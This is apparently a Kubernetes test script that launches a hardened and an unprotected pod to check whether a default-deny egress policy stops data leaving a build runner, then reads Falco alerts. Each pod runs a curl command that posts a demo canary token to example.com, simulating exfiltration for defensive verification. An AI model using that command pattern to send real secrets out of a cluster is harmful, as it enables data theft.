#!/usr/bin/env bash
set -euo pipefail

NS="fortress-runners"
CANARY="fortress-canary-demo-only-not-real"
IMAGE="curlimages/curl:8.11.1"

run_sim_pod() {
  local pod_name="$1"
  local role_label="$2"
  local cmd_str="$3"
  local manifest_file
  manifest_file="$(mktemp "/tmp/${pod_name}-XXXXXX.yaml")"

  cat <<YAML > "$manifest_file"
apiVersion: v1
kind: Pod
metadata:
  name: ${pod_name}
  namespace: ${NS}
  labels:
    role: ${role_label}
spec:
  restartPolicy: Never
  securityContext:
    runAsNonRoot: true
    seccompProfile:
      type: RuntimeDefault
  containers:
    - name: ${pod_name}
      image: ${IMAGE}
      env:
        - name: CANARY_TOKEN
          value: "${CANARY}"
      command:
        - sh
        - -c
        - |
          ${cmd_str}
      securityContext:
        allowPrivilegeEscalation: false
        runAsNonRoot: true
        runAsUser: 1000
        capabilities:
          drop: ["ALL"]
YAML

  kubectl apply -f "$manifest_file"
  rm -f "$manifest_file"

  if ! kubectl wait --for=condition=Ready "pod/$pod_name" -n "$NS" --timeout=90s >/dev/null 2>&1; then
    kubectl get pod "$pod_name" -n "$NS" -o wide
    kubectl describe pod "$pod_name" -n "$NS" | tail -n 25
  fi

  sleep 6
  kubectl logs -n "$NS" "$pod_name" || true
  kubectl delete pod -n "$NS" "$pod_name" --ignore-not-found
}

echo "[1/3] Testing unprotected runner pod (no egress block)..."
run_sim_pod "sim-unprotected" "unprotected-runner" \
  'curl -sS -m 5 --data-urlencode "leak=$CANARY" https://example.com >/dev/null && echo "UNPROTECTED_EGRESS_SUCCEEDED" || echo "UNPROTECTED_EGRESS_FAILED"'

echo "[2/3] Testing hardened build-runner pod (default-deny egress active)..."
run_sim_pod "sim-hardened" "build-runner" \
  'if curl -sS -m 5 --data-urlencode "leak=$CANARY" https://example.com >/dev/null 2>&1; then echo "ERROR_EGRESS_ALLOWED"; else echo "BLOCKED_BY_NETWORK_POLICY"; fi'

echo "[3/3] Checking recent Falco runtime alerts..."
kubectl logs -n falco -l app.kubernetes.io/name=falco --tail=20 || true
